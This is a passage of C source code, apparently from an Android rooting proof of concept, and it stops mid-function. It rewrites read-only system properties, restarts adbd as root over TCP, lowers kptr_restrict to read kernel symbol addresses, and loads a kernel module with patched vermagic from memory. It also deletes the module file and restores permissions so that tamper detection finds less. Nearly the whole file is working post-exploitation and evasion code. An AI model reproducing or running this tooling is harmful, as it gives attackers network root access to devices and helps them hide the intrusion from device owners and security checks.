/*
 * magica.c — KernelSU "jailbreak by Magica" (PR #3268, v3.2.0) load path,
 * ported into the ASO root POC. After exploit root is achieved this module:
 *
 *   1. magica_enable_adb_root(): manipulate Android property storage like
 *      ksud magica::enable_adb_root — chmod /dev/__properties__ files,
 *      resetprop ro.debuggable=1 ro.adb.secure=0, restart adbd with
 *      service.adb.root=1 + tcp port. adbd then runs as root over TCP.
 *
 *   2. magica_load_module(): ksuinit::load_module — parse ELF64 module
 *      from memory, resolve every SHN_UNDEF symbol against /proc/kallsyms
 *      (write st_shndx=SHN_ABS + st_value), init_module() syscall; on
 *      failure read /dev/kmsg, extract required vermagic, patch .modinfo
 *      (append/replace vermagic= entry, fix sh_offset/sh_size) and retry.
 *
 *   3. magica_post_cleanup(): restore ro.debuggable=0 ro.adb.secure=1,
 *      delete service.adb.root / service.adb.tcp.port / ro.boot.selinux,
 *      restart adbd (ksud magica::disable_adb_root equivalent).
 *
 * The userland "late-load" stages (ksud install, module scripts, sepolicy,
 * system.prop, metamodule overlay mount) are NOT reimplemented — ksud
 * itself performs them once the ko is loaded; this file only wires the
 * Magica bootstrap so a real kernelsu.ko (built for this KMI) can be
 * injected from memory.
 */

#include "common.h"
#include <elf.h>
#include <sys/syscall.h>
#include <sys/xattr.h>

/* ---- property storage manipulation (magica::enable_adb_root) ---- */

/*
 * exec() helper that strips LD_PRELOAD before exec: we run under
 * LD_PRELOAD=gl-aso.so, and system()/fork+exec would inherit it — the
 * child would re-run the exploit constructor (recursive jailbreak /
 * property daemon corruption). Always unsetenv("LD_PRELOAD") in the
 * child before exec'ing /system/bin/setprop etc.
 */
static int magica_run(const char *bin, char *const argv[]) {
  pid_t pid = fork();
  if (pid < 0) {
    return -1;
  }
  if (pid == 0) {
    unsetenv("LD_PRELOAD");
    unsetenv("LD_LIBRARY_PATH");
    execv(bin, argv);
    _exit(127);
  }
  int status = 0;
  /*
   * AUDIT M (2026-12-05): waitpid() was unchecked. On EINTR (this project
   * arms SIGALRM in several places) `status` stayed 0, which WIFEXITED(0) &&
   * WEXITSTATUS(0)==0 reports as "command succeeded" — a false success on
   * the setprop path.
   */
  for (;;) {
    if (waitpid(pid, &status, 0) >= 0) {
      break;
    }
    if (errno != EINTR) {
      return -1;
    }
  }
  return WIFEXITED(status) && WEXITSTATUS(status) == 0 ? 0 : -1;
}

static int magica_setprop(const char *prop, const char *value) {
  /* setprop works for non-ro properties; exec real binary without
   * LD_PRELOAD (see magica_run). */
  if (access("/system/bin/setprop", X_OK) != 0) {
    return -1;
  }
  char *argv[] = {
      (char *)"/system/bin/setprop", (char *)prop, (char *)value, NULL,
  };
  return magica_run("/system/bin/setprop", argv);
}

/* resetprop-style set of ro.* props: write the serialized property area
 * directly (bionic rejects ro.* via __system_property_set). Android
 * 14+/16 stores props in /dev/__properties__/<context> files as a
 * serialized trie; resetprop mmaps the file, locates the entry and
 * overwrites the value in place. We replicate that here.
 *
 * Layout of a serialized property file (system/core/property_area):
 *   serialized_info (2 x prop_area) — trie nodes; entries store the
 *   prop name at node + VALUE_OFF, value bytes follow. For the small
 *   props we touch (ro.debuggable/ro.adb.secure) the value is stored
 *   contiguously after the name as "<name>\0<value>\0" in practice.
 */

/* AOSP bionic property area layout (Android 12+, PROP_AREA_VERSION 0xfc6ed0ab):
 *   struct prop_area { uint32_t bytes_used; uint32_t serial; uint32_t magic;
 *                       uint32_t version; uint32_t reserved[28]; char data[0]; }
 *   struct prop_bt { uint32_t namelen; uint32_t prop; uint32_t left;
 *                    uint32_t right; uint32_t children; char name[0]; }
 *   struct prop_info { uint32_t serial; union { char value[92];
 *                       struct { char error[56]; uint32_t offset; } long_prop; };
 *                      char name[0]; }
 * offsets are relative to data_ (i.e. the file base + sizeof(prop_area)).
 * prop value serial: bits[31:24]=value len, bit16=kLongFlag, bit0=dirty.
 */
#define PROP_AREA_MAGIC 0x504f5250U
#define PROP_AREA_VERSION 0xfc6ed0abU
#define PROP_AREA_VERSION_COMPAT 0x45434f76U
#define PROP_VALUE_MAX 92
#define PROP_BT_HDR (4 + 4 * 4) /* namelen + prop/left/right/children */
#define PROP_INFO_HDR (4 + 92)  /* serial + value[92] */
#define SERIAL_VALUE_LEN(s) ((s) >> 24)
#define SERIAL_DIRTY(s) ((s) & 1)
#define PROP_LONG_FLAG (1U << 16)

struct magica_prop_bt {
  uint32_t namelen;
  uint32_t prop;
  uint32_t left;
  uint32_t right;
  uint32_t children;
  char name[]; /* flexible: namelen bytes + NUL */
};

struct magica_prop_info {
  uint32_t serial;
  union {
    char value[PROP_VALUE_MAX];
    struct {
      char error[56];
      uint32_t offset;
    } long_prop;
  };
  /* char name[] follows */
};

/* resolve a trie node offset (relative to area data base) */
static struct magica_prop_bt *magica_bt(uint8_t *data, uint32_t off) {
  return (struct magica_prop_bt *)(data + off);
}
static struct magica_prop_info *magica_pi(uint8_t *data, uint32_t off) {
  return (struct magica_prop_info *)(data + off);
}

/* find a child node by name inside the binary subtree rooted at `bt`. */
static struct magica_prop_bt *magica_find_bt(struct magica_prop_bt *bt,
                                             uint8_t *data, const char *name,
                                             uint32_t namelen) {
  while (bt != NULL) {
    uint32_t blen = bt->namelen;
    uint32_t cmp_len = namelen < blen ? namelen : blen;
    int cmp = memcmp(name, bt->name, cmp_len);
    if (cmp == 0) {
      if (namelen == blen) {
        return bt;
      }
      cmp = namelen < blen ? -1 : 1;
    }
    if (cmp < 0) {
      if (bt->left == 0) {
        return NULL;
      }
      bt = magica_bt(data, bt->left);
    } else {
      if (bt->right == 0) {
        return NULL;
      }
      bt = magica_bt(data, bt->right);
    }
  }
  return NULL;
}

/* walk the trie from the root node for the full dotted name. */
static struct magica_prop_info *magica_find_prop(uint8_t *data,
                                                 const char *name) {
  /* root node sits at the very start of data (bytes_used >= sizeof(prop_bt)) */
  struct magica_prop_bt *cur = magica_bt(data, 0);
  if (cur->namelen == 0 || cur->namelen > 255) {
    /* root namelen is 0 in practice */
  }
  const char *remaining = name;
  struct magica_prop_bt *child = cur;
  while (remaining && *remaining) {
    const char *sep = strchr(remaining, '.');
    uint32_t substr = sep ? (uint32_t)(sep - remaining)
                          : (uint32_t)strlen(remaining);
    if (substr == 0) {
      return NULL;
    }
    if (child->children == 0) {
      return NULL;
    }
    struct magica_prop_bt *root = magica_bt(data, child->children);
    child = magica_find_bt(root, data, remaining, substr);
    if (child == NULL) {
      return NULL;
    }
    if (!sep) {
      break;
    }
    remaining = sep + 1;
  }
  if (child == NULL || child->prop == 0) {
    return NULL;
  }
  return magica_pi(data, child->prop);
}

/* write a new value into an existing prop_info (serial protocol). */
static int magica_set_prop_info(struct magica_prop_info *pi, uint8_t *data,
                                const char *value) {
  uint32_t serial = pi->serial;
  uint32_t vlen = (uint32_t)strlen(value);
  if (vlen >= PROP_VALUE_MAX) {
    return -1;
  }
  /* AUDIT R42: long_prop.offset is attacker/corruption-controllable — never
   * follow PROP_LONG_FLAG, only short inline values are written in place. */
  if (serial & PROP_LONG_FLAG) {
    return -1;
  }
  /* AUDIT R42: dirty -> write value -> publish new serial via RELEASE. */
  uint32_t dirty = (serial & 0x00ffffffU) | 1U;
  __atomic_store_n(&pi->serial, dirty, __ATOMIC_RELEASE);
  memset(pi->value, 0, PROP_VALUE_MAX);
  memcpy(pi->value, value, vlen + 1);
  uint32_t new_serial = (vlen << 24) | ((dirty + 1) & 0x00ffffffU);
  __atomic_store_n(&pi->serial, new_serial, __ATOMIC_RELEASE);
  return 0;
}

/*
 * AUDIT H-6 (round 2, 2026-12-05): enable_adb_root() runs
 *   chmod("/dev/__properties__", 0755)   and chmod(<each file>, 0644)
 * so that a plain O_RDWR works without CAP_DAC_OVERRIDE. Nothing ever put the
 * modes back, leaving the property area world-readable for the rest of the
 * boot (a tamper signal and an information leak). Remember what we changed so
 * post cleanup can undo it.
 */
#define MAGICA_PROP_DIR "/dev/__properties__"
#define MAGICA_PROP_MAX_SAVED 256 /* AUDIT R42 */

struct magica_saved_mode {
  char path[192];
  mode_t mode;
};
static struct magica_saved_mode g_saved_modes[MAGICA_PROP_MAX_SAVED];
static int g_saved_mode_cnt;
static mode_t g_saved_dir_mode;
static int g_saved_dir_valid;

static void magica_save_and_chmod(const char *path, mode_t want);

static int magica_write_prop_value(const char *name, const char *value) {
  /* /dev/__properties__ is 0711 (no read) — opendir needs read. As root,
   * chmod the dir + files first (this is also what magica does). */
  (void)chmod("/dev/__properties__", 0755);
  DIR *dir = opendir("/dev/__properties__");
  if (!dir) {
    pr_warning("magica: opendir /dev/__properties__ failed errno=%d (%s)\n",
               errno, strerror(errno));
    fsync(STDERR_FILENO);
    return -1;
  }
  struct dirent *de;
  int rc = -1;
  int nfiles = 0, nvalid = 0, nhits = 0;
  while ((de = readdir(dir)) != NULL) {
    if (de->d_name[0] == '.' ||
        strcmp(de->d_name, "properties_serial") == 0) {
      continue;
    }
    nfiles++;
    char path[192];
    snprintf(path, sizeof(path), "/dev/__properties__/%s", de->d_name);
    int fd = open(path, O_RDWR);
    if (fd < 0) {
      continue;
    }
    struct stat st;
    if (fstat(fd, &st) != 0 || st.st_size <= 0) {
      close(fd);
      continue;
    }
    void *map = mmap(NULL, (size_t)st.st_size, PROT_READ | PROT_WRITE,
                     MAP_SHARED, fd, 0);
    close(fd);
    if (map == MAP_FAILED) {
      continue;
    }
    /* validate prop_area header: magic + version at +8/+12 */
    if (st.st_size >= 128) {
      uint8_t *m = (uint8_t *)map;
      uint32_t magic = *(uint32_t *)(m + 8);
      uint32_t version = *(uint32_t *)(m + 12);
      if (magic == PROP_AREA_MAGIC &&
          (version == PROP_AREA_VERSION ||
           version == PROP_AREA_VERSION_COMPAT)) {
        nvalid++;
        /* data area starts after the 128-byte prop_area header */
        uint8_t *data = m + 128;
        struct magica_prop_info *pi = magica_find_prop(data, name);
        if (pi != NULL) {
          nhits++;
          if (magica_set_prop_info(pi, data, value) == 0) {
            /* AUDIT R42: struct prop_area layout is bytes_used@0, serial_@4,
             * magic@8, version@12 (matches offsets used above). Bump serial_
             * with release semantics and wake futex waiters on both serials. */
            uint32_t *area_serial = (uint32_t *)(m + 4);
            uint32_t as_old =
                __atomic_load_n(area_serial, __ATOMIC_RELAXED);
            __atomic_store_n(area_serial, as_old + 1, __ATOMIC_RELEASE);
            (void)syscall(SYS_futex, &pi->serial, FUTEX_WAKE_PRIVATE, 1,
                          NULL, NULL, 0);
            (void)syscall(SYS_futex, area_serial, FUTEX_WAKE_PRIVATE, 1,
                          NULL, NULL, 0);
            rc = 0;
          }
        }
      } else {
        pr_warning("magica: %s magic=%08x version=%08x (skip)\n",
                   de->d_name, magic, version);
      }
    }
    munmap(map, (size_t)st.st_size);
    if (rc == 0) {
      break;
    }
  }
  closedir(dir);
  pr_info("magica: prop scan name=%s files=%d valid=%d hits=%d rc=%d\n",
          name, nfiles, nvalid, nhits, rc);
  fsync(STDERR_FILENO);
  return rc;
}

int magica_enable_adb_root(uint16_t port) {
  /* diagnostic: what is the actual runtime identity/state here? */
  {
    errno = 0;
    int ef = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
    int open_errno = errno;
    char eb = '?';
    if (ef >= 0) {
      char b;
      if (read(ef, &b, 1) == 1) {
        eb = b;
      }
      close(ef);
    }
    pr_info("magica: ident uid=%d euid=%d gid=%d enforce_file=%c "
            "open_errno=%d\n",
            getuid(), geteuid(), getgid(), eb, open_errno);
    fsync(STDERR_FILENO);
  }
  pr_info("magica: enable_adb_root port=%u\n", port);
  fsync(STDERR_FILENO);

  /* 1. make property storage writable (magica chmods the context files).
   * The dir itself is 0711 — add read so opendir works, and chmod files
   * to 0644 so plain O_RDWR (no CAP_DAC_OVERRIDE dependence) succeeds.
   * AUDIT H-6 (round 2): remember the original modes so post cleanup can
   * put them back instead of leaving the area world-readable all boot. */
  /* AUDIT R42: a previous enable may have left saved modes un-restored —
   * restore them first and reset the table so we never record our own
   * already-chmodded 0755/0644 modes as the "original" ones. */
  if (g_saved_mode_cnt > 0 || g_saved_dir_valid) {
    for (int i = g_saved_mode_cnt - 1; i >= 0; i--) {
      (void)chmod(g_saved_modes[i].path, g_saved_modes[i].mode);
    }
    g_saved_mode_cnt = 0;
    if (g_saved_dir_valid) {
      (void)chmod(MAGICA_PROP_DIR, g_saved_dir_mode);
      g_saved_dir_valid = 0;
    }
  }
  {
    struct stat st;
    if (stat(MAGICA_PROP_DIR, &st) == 0) {
      g_saved_dir_mode = st.st_mode & 07777;
      g_saved_dir_valid = 1;
    }
  }
  magica_save_and_chmod(MAGICA_PROP_DIR, 0755);
  DIR *dir = opendir(MAGICA_PROP_DIR);
  if (dir) {
    struct dirent *de;
    while ((de = readdir(dir)) != NULL) {
      /* AUDIT R42: properties_serial is not a serialized context area. */
      if (de->d_name[0] == '.' ||
          strcmp(de->d_name, "properties_serial") == 0) {
        continue;
      }
      char path[192];
      snprintf(path, sizeof(path), "/dev/__properties__/%s", de->d_name);
      magica_save_and_chmod(path, 0644);
    }
    closedir(dir);
  } else {
    pr_warning("magica: enable opendir failed errno=%d (%s)\n", errno,
               strerror(errno));
  }

  /* 2. ro.debuggable=1 ro.adb.secure=0 (direct property-area write) */
  int d = magica_write_prop_value("ro.debuggable", "1");
  int s = magica_write_prop_value("ro.adb.secure", "0");
  pr_info("magica: ro.debuggable=%d ro.adb.secure=%d (prop-area write)\n", d, s);

  /* 3. restart adbd as root over TCP (setprop, no LD_PRELOAD) */
  char port_str[8];
  snprintf(port_str, sizeof(port_str), "%u", port);
  int r1 = magica_setprop("service.adb.root", "1");
  int r2 = magica_setprop("service.adb.tcp.port", port_str);
  int r3 = magica_setprop("ctl.restart", "adbd");
  if (r3 != 0) {
    /* ColorOS property_service rejects ctl.restart from our context.
     * run113 lesson: SIGKILLing adbd buys NOTHING here (the very props
     * that would make the restarted adbd root were rejected too) and
     * costs everything — adb drops offline mid-run, ColorOS storms the
     * CPU (load 240), and the device eventually reboots. Root shell is
     * already served by the su daemon; opt back in explicitly with
     * GHOSTLOCK_KILL_ADBD=1 if the prop writes ever succeed. */
    if (getenv("GHOSTLOCK_KILL_ADBD")) {
      pr_warning("magica: ctl.restart rejected; killing adbd (env opt-in)\n");
      fsync(STDERR_FILENO);
      DIR *pd = opendir("/proc");
      if (pd) {
        struct dirent *pde;
        while ((pde = readdir(pd)) != NULL) {
          long pl = strtol(pde->d_name, NULL, 10);
          if (pl <= 1) {
            continue;
          }
          char cp[64];
          snprintf(cp, sizeof(cp), "/proc/%ld/comm", pl);
          FILE *cf = fopen(cp, "r");
          if (!cf) {
            continue;
          }
          char comm[64];
          if (fgets(comm, sizeof(comm), cf) &&
              strncmp(comm, "adbd", 4) == 0) {
            kill((pid_t)pl, SIGKILL);
            r3 = 0;
          }
          fclose(cf);
        }
        closedir(pd);
      }
    } else {
      pr_warning("magica: ctl.restart rejected; keeping adbd alive "
                 "(set GHOSTLOCK_KILL_ADBD=1 to force-kill)\n");
      fsync(STDERR_FILENO);
    }
  }
  pr_info("magica: adbd restart root=%d tcp=%d restart=%d\n", r1, r2, r3);
  fsync(STDERR_FILENO);
  return (d == 0 && s == 0) ? 1 : 0;
}

/*
 * AUDIT H-6 (round 2, 2026-12-05): enable_adb_root() runs
 *   chmod("/dev/__properties__", 0755)   and chmod(<each file>, 0644)
 * so that a plain O_RDWR works without CAP_DAC_OVERRIDE. Nothing ever put the
 * modes back, leaving the property area world-readable for the rest of the
 * boot (a tamper signal and an information leak). Remember what we changed so
 * post cleanup can undo it.
 */
static void magica_save_and_chmod(const char *path, mode_t want) {
  struct stat st;
  if (stat(path, &st) != 0) {
    return;
  }
  /* AUDIT R42: only chmod after the original mode is recorded so cleanup
   * can always undo it; when full, skip chmod and warn instead. */
  if (g_saved_mode_cnt >= MAGICA_PROP_MAX_SAVED) {
    pr_warning("magica: saved-mode table full (%d) — skipping chmod %s\n",
               MAGICA_PROP_MAX_SAVED, path);
    fsync(STDERR_FILENO);
    return;
  }
  snprintf(g_saved_modes[g_saved_mode_cnt].path,
           sizeof(g_saved_modes[g_saved_mode_cnt].path), "%s", path);
  g_saved_modes[g_saved_mode_cnt].mode = st.st_mode & 07777;
  g_saved_mode_cnt++;
  if ((st.st_mode & 07777) != want) {
    (void)chmod(path, want);
  }
}

/* AUDIT H-5/H-6 (round 2): restore both the values AND the modes, and report
 * what actually happened instead of returning 1 unconditionally. */
int magica_post_cleanup(void) {
  pr_info("magica: post cleanup (disable adb root)\n");
  fsync(STDERR_FILENO);
  int ok = 1;
  if (magica_write_prop_value("ro.debuggable", "0") != 0) {
    pr_warning("magica: restore ro.debuggable=0 FAILED\n");
    fsync(STDERR_FILENO);
    ok = 0;
  }
  if (magica_write_prop_value("ro.adb.secure", "1") != 0) {
    pr_warning("magica: restore ro.adb.secure=1 FAILED\n");
    fsync(STDERR_FILENO);
    ok = 0;
  }
  const char *dels[] = {
      "service.adb.root", "service.adb.tcp.port", "ro.boot.selinux",
  };
  for (size_t i = 0; i < sizeof(dels) / sizeof(dels[0]); i++) {
    if (magica_setprop(dels[i], "") != 0) {
      pr_info("magica: setprop %s \"\" returned nonzero (may be ro/absent)\n",
              dels[i]);
      fsync(STDERR_FILENO);
    }
  }
  /*
   * AUDIT H-6: put the property-area permissions back. Without this the dir
   * stays 0755 and every context file 0644 for the rest of the boot.
   */
  for (int i = g_saved_mode_cnt - 1; i >= 0; i--) {
    if (chmod(g_saved_modes[i].path, g_saved_modes[i].mode) != 0) {
      pr_warning("magica: chmod restore %s -> %04o FAILED errno=%d\n",
                 g_saved_modes[i].path, (unsigned)g_saved_modes[i].mode, errno);
      fsync(STDERR_FILENO);
    }
  }
  g_saved_mode_cnt = 0;
  if (g_saved_dir_valid) {
    if (chmod(MAGICA_PROP_DIR, g_saved_dir_mode) != 0) {
      pr_warning("magica: chmod restore %s -> %04o FAILED errno=%d\n",
                 MAGICA_PROP_DIR, (unsigned)g_saved_dir_mode, errno);
      fsync(STDERR_FILENO);
    } else {
      pr_info("magica: %s mode restored to %04o\n", MAGICA_PROP_DIR,
              (unsigned)g_saved_dir_mode);
    }
    g_saved_dir_valid = 0;
  }
  (void)magica_setprop("ctl.restart", "adbd");
  fsync(STDERR_FILENO);
  return ok;
}

/* ---- ELF64 module loader (ksuinit::load_module) ---- */

/*
 * AUDIT H-3 (round 2, 2026-12-05): this read the module with fopen() and then
 * init_module()'d the result. Two problems:
 *   - fopen() follows symlinks, and the default path is
 *     /data/local/tmp/kernelsu.ko, which is shell:shell 0771 — any shell-uid
 *     process can plant a .ko (or a symlink to one) and have it loaded into the
 *     kernel by our root child. That is exactly the threat model umh_root.c
 *     documents for its own script (H-6), and the .ko case is worse: it is
 *     kernel code, not a shell script.
 *   - no size cap, so a symlink to a huge file turns into a malloc bomb.
 *
 * Load through an O_NOFOLLOW fd, require a regular file with an acceptable
 * owner/mode, and cap the size.
 */
#define MAGICA_MODULE_MAX_BYTES (16u << 20)

static int magica_read_file(const char *path, unsigned char **out,
                            size_t *out_len) {
  int fd = open(path, O_RDONLY | O_CLOEXEC | O_NOFOLLOW);
  if (fd < 0) {
    pr_warning("magica: refusing to open module %s errno=%d%s\n", path, errno,
               errno == ELOOP ? " (symlink — O_NOFOLLOW)" : "");
    fsync(STDERR_FILENO);
    return -1;
  }
  struct stat st;
  if (fstat(fd, &st) != 0) {
    close(fd);
    return -1;
  }
  if (!S_ISREG(st.st_mode)) {
    pr_warning("magica: module %s is not a regular file (mode=%06o)\n", path,
               (unsigned)st.st_mode);
    fsync(STDERR_FILENO);
    close(fd);
    return -1;
  }
  /* shell (2000) may own the file — the operator pushed it. Nobody else. */
  if (st.st_uid != 0 && st.st_uid != 2000) {
    pr_warning("magica: module %s has unexpected owner uid=%u — refusing\n",
               path, (unsigned)st.st_uid);
    fsync(STDERR_FILENO);
    close(fd);
    return -1;
  }
  if (st.st_mode & (S_IWGRP | S_IWOTH)) {
    /* AUDIT R42: already O_NOFOLLOW-opened and owned by root/shell — fix
     * adb push 0664/0666 modes in place rather than refusing the module. */
    if (fchmod(fd, 0644) != 0) {
      pr_warning("magica: module %s group/world-writable (mode=%06o) and "
                 "fchmod 0644 failed errno=%d — refusing\n", path,
                 (unsigned)st.st_mode, errno);
      fsync(STDERR_FILENO);
      close(fd);
      return -1;
    }
    pr_warning("magica: module %s had group/world-writable mode=%06o — "
               "corrected to 0644 via fchmod, continuing\n", path,
               (unsigned)st.st_mode);
    st.st_mode = (st.st_mode & ~0777) | 0644;
  }
  if (st.st_size <= 0 || (uint64_t)st.st_size > MAGICA_MODULE_MAX_BYTES) {
    pr_warning("magica: module %s has implausible size %lld\n", path,
               (long long)st.st_size);
    fsync(STDERR_FILENO);
    close(fd);
    return -1;
  }
  size_t sz = (size_t)st.st_size;
  unsigned char *buf = malloc(sz);
  if (!buf) {
    close(fd);
    return -1;
  }
  size_t got = 0;
  while (got < sz) {
    ssize_t n = read(fd, buf + got, sz - got);
    if (n < 0) {
      if (errno == EINTR) {
        continue;
      }
      free(buf);
      close(fd);
      return -1;
    }
    if (n == 0) {
      break;
    }
    got += (size_t)n;
  }
  close(fd);
  if (got != sz) {
    free(buf);
    return -1;
  }
  *out = buf;
  *out_len = sz;
  return 0;
}

/* ---- kallsyms streaming walk (ksuinit::kernel_symbols_iter) ----
 *
 * ksuinit opens /proc/kallsyms once and streams it line by line, stopping
 * as soon as a module symbol line appears (a line with more than the three
 * addr/type/name fields). We do the same with raw read(2) buffering rather
 * than stdio — a bulk stdio read of this seq_file wedged earlier runs.
 *
 * Android ships kptr_restrict=2: even root reads kallsyms addresses as 0.
 * ksuinit lowers it to 1 for the walk and restores the original string via
 * Kptr::Drop on EVERY exit path; the guard below mirrors that RAII.
 */
#define MAGICA_KPTR_PATH "/proc/sys/kernel/kptr_restrict"
#define MAGICA_KALLSYMS_PATH "/proc/kallsyms"
/* Upstream stops purely on the module-symbol boundary. Keep a generous cap
 * anyway so a wedged/malformed seq_file can never spin the exploit forever
 * — real kernels expose well under half a million lines. */
#define MAGICA_KALLSYMS_MAX_LINES (4u << 20)

struct magica_kptr_guard {
  int active;
  char saved[32];
};

static int magica_kptr_restrict_lower(struct magica_kptr_guard *g) {
  g->active = 0;
  g->saved[0] = '\0';
  int fd = open(MAGICA_KPTR_PATH, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return -1;
  }
  ssize_t n = read(fd, g->saved, sizeof(g->saved) - 1);
  close(fd);
  if (n <= 0) {
    return -1;
  }
  g->saved[n] = '\0';
  int w = open(MAGICA_KPTR_PATH, O_WRONLY | O_CLOEXEC);
  if (w < 0) {
    return -1;
  }
  ssize_t wn = write(w, "1", 1);
  close(w);
  if (wn != 1) {
    return -1;
  }
  g->active = 1;
  pr_info("magica: kptr_restrict %d -> 1 (kallsyms addresses visible)\n",
          atoi(g->saved));
  fsync(STDERR_FILENO);
  return 0;
}

/* Kptr::Drop parity: restore the pre-exploit value; safe to call twice. */
static void magica_kptr_restrict_restore(struct magica_kptr_guard *g) {
  if (!g->active) {
    return;
  }
  int w = open(MAGICA_KPTR_PATH, O_WRONLY | O_CLOEXEC);
  if (w >= 0) {
    (void)write(w, g->saved, strlen(g->saved));
    close(w);
    pr_info("magica: kptr_restrict restored to %d\n", atoi(g->saved));
    fsync(STDERR_FILENO);
  }
  g->active = 0;
}

struct magica_line_stream {
  int fd;
  char buf[1 << 16];
  size_t len;      /* valid bytes in buf */
  size_t consumed; /* bytes handed to the caller since the last compaction */
};

/* Return 1 with out/out_len pointing into the stream buffer (NOT
 * NUL-terminated), 0 at EOF, -1 on read error.
 *
 * The returned pointer aliases r->buf, so compaction of the consumed
 * prefix must wait until the NEXT call — otherwise the memmove would
 * overwrite the very line we just handed back (off-by-one-line bug). */
static int magica_stream_next_line(struct magica_line_stream *r, char **out,
                                   size_t *out_len) {
  if (r->consumed > 0) {
    memmove(r->buf, r->buf + r->consumed, r->len - r->consumed);
    r->len -= r->consumed;
    r->consumed = 0;
  }
  for (;;) {
    char *nl = memchr(r->buf, '\n', r->len);
    if (nl != NULL) {
      size_t n = (size_t)(nl - r->buf);
      *out = r->buf;
      *out_len = n;
      r->consumed = n + 1; /* compact on the next call, not now */
      return 1;
    }
    if (r->len == sizeof(r->buf)) {
      /* A kallsyms line never approaches 64 KiB; drop the overlong
       * buffer rather than grow it without bound. */
      r->len = 0;
    }
    ssize_t n = read(r->fd, r->buf + r->len, sizeof(r->buf) - r->len);
    if (n < 0) {
      if (errno == EINTR) {
        continue;
      }
      return -1;
    }
    if (n == 0) {
      if (r->len > 0) {
        *out = r->buf;
        *out_len = r->len;
        r->len = 0;
        return 1;
      }
      return 0;
    }
    r->len += (size_t)n;
  }
}

/* Parse "<addr> <type> <name>". Returns 1 for a kernel symbol, 0 when the
 * line is malformed or carries a 4th field — a module symbol, exactly where
 * upstream's map_while stops. Strips a trailing "$..."/".llvm." suffix from
 * the name (upstream find("$").or_else(|| find(".llvm."))). */
static int magica_parse_kallsym_line(const char *line, size_t line_len,
                                     uint64_t *addr, char *name,
                                     size_t name_cap) {
  const char *p = line;
  const char *end = line + line_len;
  const char *f;
  size_t flen;
  size_t cut;
  char hex[33];
  char *hex_end = NULL;

  while (p < end && (*p == ' ' || *p == '\t')) {
    p++;
  }
  f = p;
  while (p < end && *p != ' ' && *p != '\t') {
    p++;
  }
  flen = (size_t)(p - f);
  if (flen == 0 || flen >= sizeof(hex)) {
    return 0;
  }
  memcpy(hex, f, flen);
  hex[flen] = '\0';
  unsigned long long parsed = strtoull(hex, &hex_end, 16);
  if (hex_end == hex || *hex_end != '\0') {
    return 0;
  }
  /* type field (ignored) */
  while (p < end && (*p == ' ' || *p == '\t')) {
    p++;
  }
  f = p;
  while (p < end && *p != ' ' && *p != '\t') {
    p++;
  }
  if (p == f) {
    return 0;
  }
  /* name field */
  while (p < end && (*p == ' ' || *p == '\t')) {
    p++;
  }
  f = p;
  while (p < end && *p != ' ' && *p != '\t') {
    p++;
  }
  flen = (size_t)(p - f);
  if (flen == 0 || flen >= name_cap) {
    return 0;
  }
  /* a 4th field means a module symbol: stop the walk */
  while (p < end && (*p == ' ' || *p == '\t')) {
    p++;
  }
  if (p != end) {
    return 0;
  }
  cut = flen;
  for (size_t i = 0; i < flen; i++) {
    if (f[i] == '$') {
      cut = i;
      break;
    }
  }
  if (cut == flen) {
    for (size_t i = 0; i + 6 <= flen; i++) {
      if (memcmp(f + i, ".llvm.", 6) == 0) {
        cut = i;
        break;
      }
    }
  }
  memcpy(name, f, cut);
  name[cut] = '\0';
  *addr = (uint64_t)parsed;
  return 1;
}

/* Callback returns 0 to stop the walk (all outstanding symbols resolved),
 * non-zero to keep going — mirrors for_each_kernel_symbols' Result<bool>. */
typedef int (*magica_ksym_cb)(void *ctx, const char *name, uint64_t addr);

static int magica_for_each_kernel_symbols(magica_ksym_cb cb, void *ctx) {
  struct magica_kptr_guard kptr;
  struct magica_line_stream stream;
  unsigned long long lines = 0;
  int rc = 0;

  if (magica_kptr_restrict_lower(&kptr) != 0) {
    pr_warning("magica: cannot lower kptr_restrict\n");
    fsync(STDERR_FILENO);
    return -1;
  }
  int fd = open(MAGICA_KALLSYMS_PATH, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    pr_warning("magica: cannot open %s errno=%d\n", MAGICA_KALLSYMS_PATH,
               errno);
    fsync(STDERR_FILENO);
    magica_kptr_restrict_restore(&kptr);
    return -1;
  }
  stream.fd = fd;
  stream.len = 0;
  stream.consumed = 0;
  for (;;) {
    char *line = NULL;
    size_t line_len = 0;
    int got = magica_stream_next_line(&stream, &line, &line_len);
    if (got <= 0) {
      rc = got;
      break;
    }
    if (++lines > (unsigned long long)MAGICA_KALLSYMS_MAX_LINES) {
      pr_warning("magica: kallsyms walk hit %u-line guard\n",
                 (unsigned)MAGICA_KALLSYMS_MAX_LINES);
      fsync(STDERR_FILENO);
      break;
    }
    uint64_t addr = 0;
    char name[256];
    if (!magica_parse_kallsym_line(line, line_len, &addr, name,
                                   sizeof(name))) {
      break; /* module symbol or malformed line: upstream stops here */
    }
    if (!cb(ctx, name, addr)) {
      break; /* all outstanding symbols resolved */
    }
  }
  close(fd);
  magica_kptr_restrict_restore(&kptr);
  return rc < 0 ? -1 : 0;
}

/* the .ko blob on /data/local/tmp is a tamper-detection surface (file
 * scans). Once init_module succeeded the kernel holds its own copy;
 * unlink the file unless GHOSTLOCK_KEEP_MODULE=1. */
static void magica_unlink_module(const char *path) {
  char *keep = getenv("GHOSTLOCK_KEEP_MODULE");
  if (keep && keep[0] == '1') {
    return;
  }
  if (unlink(path) == 0) {
    pr_info("magica: module file removed (%s)\n", path);
    fsync(STDERR_FILENO);
  }
}

/* Overflow-checked addition/multiplication, mirroring upstream's
 * checked_add. A malformed module (the .ko is a tamper surface on
 * /data/local/tmp) must be rejected, never allowed to wrap size_t into a
 * huge memset/memcpy. Returns 1 on overflow. */
static int magica_add_overflow(size_t a, size_t b, size_t *out) {
  if (a > (size_t)-1 - b) {
    return 1;
  }
  *out = a + b;
  return 0;
}

static int magica_mul_overflow(size_t a, size_t b, size_t *out) {
  if (a != 0 && b > (size_t)-1 / a) {
    return 1;
  }
  *out = a * b;
  return 0;
}

static uint64_t magica_elf_word(const unsigned char *p, int le) {
  uint64_t v = 0;
  if (le) {
    for (int i = 0; i < 8; i++) {
      v |= ((uint64_t)p[i]) << (8 * i);
    }
  } else {
    for (int i = 0; i < 8; i++) {
      v = (v << 8) | p[i];
    }
  }
  return v;
}

static void magica_elf_write_word(unsigned char *p, uint64_t v, int le) {
  if (le) {
    for (int i = 0; i < 8; i++) {
      p[i] = (unsigned char)(v >> (8 * i));
    }
  } else {
    for (int i = 0; i < 8; i++) {
